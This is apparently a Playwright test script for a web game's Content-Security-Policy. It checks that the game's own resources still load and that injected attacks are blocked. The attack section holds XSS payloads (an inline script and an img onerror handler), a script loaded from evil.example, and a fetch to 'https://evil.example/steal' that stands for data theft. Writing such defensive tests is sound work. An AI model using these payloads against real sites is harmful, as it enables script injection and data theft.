# v96: the site's Content-Security-Policy must not block anything the game needs, and must block injected scripts.
import asyncio, base64, hashlib, os, re, subprocess, sys, time
from playwright.async_api import async_playwright
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
FAILS = []
def check(c, m):
    print(('PASS ' if c else 'FAIL ') + m)
    if not c: FAILS.append(m)
SEEN = "try{localStorage.setItem('qatch-auth-seen','1');localStorage.setItem('taza-tour','1');localStorage.setItem('qatch-pass',JSON.stringify({until:Date.now()+9e9}));localStorage.setItem('qatch-gopen','*');}catch(e){};window.__csp=[];document.addEventListener('securitypolicyviolation',e=>window.__csp.push(e.effectiveDirective+' '+e.blockedURI));"
PNG = base64.b64decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==')
async def main():
    for f in ('index.html', 'host.html'):
        h = open(os.path.join(ROOT, f), encoding='utf-8').read()
        pol = re.search(r'http-equiv="Content-Security-Policy" content="([^"]+)"', h)
        body = h.split('<script>', 1)[1].rsplit('</script>', 1)[0]
        sha = base64.b64encode(hashlib.sha256(body.encode()).digest()).decode()
        check(bool(pol) and sha in pol.group(1), f + ': policy hash matches the script')
        check(bool(pol) and "'unsafe-inline'" not in pol.group(1).split('script-src')[1].split(';')[0] and 'unsafe-eval' not in pol.group(1), f + ': no unsafe scripts allowed')
        check(h.count('<script') == 1, f + ': only one script tag')
    srv = subprocess.Popen([sys.executable, '-m', 'http.server', '8896', '--bind', '127.0.0.1'], cwd=ROOT, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL); time.sleep(.8)
    try:
        async with async_playwright() as pw:
            exe = '/usr/bin/google-chrome'
            b = await pw.chromium.launch(**({'executable_path': exe, 'args': ['--no-sandbox']} if os.path.exists(exe) else {}))
            c = await b.new_context(viewport={'width': 1280, 'height': 800}); await c.add_init_script(SEEN)
            hits = []
            async def route(r):
                u = r.request.url; hits.append(u)
                cors = {'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*'}
                if u.endswith('paddle.js'): return await r.fulfill(status=200, content_type='text/javascript', body="window.Paddle={ok:1}")
                if u.endswith('.css'): return await r.fulfill(status=200, content_type='text/css', body='')
                if u.endswith('.png'): return await r.fulfill(status=200, content_type='image/png', body=PNG, headers=cors)
                if 'buy.paddle.com' in u: return await r.fulfill(status=200, content_type='text/html', body='<p>checkout</p>')
                if 'wikipedia' in u: return await r.fulfill(status=200, content_type='application/json', headers=cors, body='{"query":{"pages":{}}}')
                return await r.fulfill(status=200, content_type='application/json', headers=cors, body='[]')
            await c.route(re.compile(r'^https://'), route)
            p = await c.new_page(); errs = []; p.on('pageerror', lambda e: errs.append(str(e)))
            U = 'http://127.0.0.1:8896/'
            await p.goto(U + 'index.html'); await p.wait_for_timeout(1500)
            check(await p.locator('.launch').count() == 1, 'site starts with the policy on')
            check(any('supabase.co' in u for u in hits), 'Supabase requests go out')
            await p.click('.lcard.ltaza'); await p.wait_for_timeout(400); await p.click('[data-act=go]'); await p.wait_for_timeout(1500)
            check(any('en.wikipedia.org' in u for u in hits), 'category photos request goes out')
            check(await p.evaluate("document.fonts.check('700 20px Changa')"), 'bundled fonts load')
            check(await p.evaluate("getComputedStyle(document.querySelector('.cart')).display!=='inline'"), 'styles apply')
            # what the shop and media need
            got = await p.evaluate("""async()=>{const t=(tag,o,ev='onload')=>new Promise(r=>{const e=document.createElement(tag);e[ev]=()=>r(true);e.onerror=()=>r(false);Object.assign(e,o);document.head.appendChild(e);setTimeout(()=>r('timeout'),4000)});
              const cv=document.createElement('canvas');cv.width=cv.height=2;const bl=await new Promise(r=>cv.toBlob(r));const im=s=>new Promise(r=>{const i=new Image();i.onload=()=>r(true);i.onerror=()=>r(false);i.src=s;});
              const fr=await new Promise(r=>{const f=document.createElement('iframe');f.onload=()=>r(true);f.src='https://buy.paddle.com/x';document.body.appendChild(f);setTimeout(()=>r('timeout'),4000)});
              return {paddle:await t('script',{src:'https://cdn.paddle.com/paddle/v2/paddle.js'})&&!!window.Paddle,css:await t('link',{rel:'stylesheet',href:'https://cdn.paddle.com/paddle/v2/assets/css/paddle.css'}),blob:await im(URL.createObjectURL(bl)),data:await im(cv.toDataURL()),https:await im('https://upload.wikimedia.org/a.png'),frame:fr}}""")
            check(all(v is True for v in got.values()), 'Paddle, pictures and clips allowed ' + str(got))
            v = await p.evaluate('window.__csp'); check(v == [], 'nothing the game uses is blocked ' + str(v))
            # attacks
            bad = await p.evaluate("""async()=>{window.__pwn=0;const s=document.createElement('script');s.textContent='window.__pwn=1';document.body.appendChild(s);
              const d=document.createElement('div');d.innerHTML='<img src=x onerror="window.__pwn=2">';document.body.appendChild(d);
              await new Promise(r=>{const e=document.createElement('script');e.src='https://evil.example/x.js';e.onload=()=>r();e.onerror=()=>r();document.body.appendChild(e);});
              let f=0;try{await fetch('https://evil.example/steal');f=1}catch(e){}await new Promise(r=>setTimeout(r,500));return [window.__pwn,f]}""")
            check(bad == [0, 0], 'injected scripts and data theft are blocked ' + str(bad))
            check(not any('evil.example' in u for u in hits), 'no request reached the attacker')
            # control-center game preview is an iframe of the same site
            fr = await p.evaluate("new Promise(r=>{const f=document.createElement('iframe');f.onload=()=>{try{r(!!f.contentDocument.querySelector('#app'))}catch(e){r(false)}};f.src='index.html?preview=1';document.body.appendChild(f)})")
            check(fr is True, 'admin preview frame works')
            q = await c.new_page(); await q.goto(U + 'host.html'); await q.wait_for_timeout(900)
            check(len((await q.inner_text('#app')).strip()) > 10 and await q.evaluate('window.__csp') == [], 'host card page works')
            check(errs == [], 'no page errors ' + str(errs[:3]))
            await b.close()
    finally: srv.terminate()
    print('FAILS:', ' | '.join(FAILS) if FAILS else 'none')
asyncio.run(main())
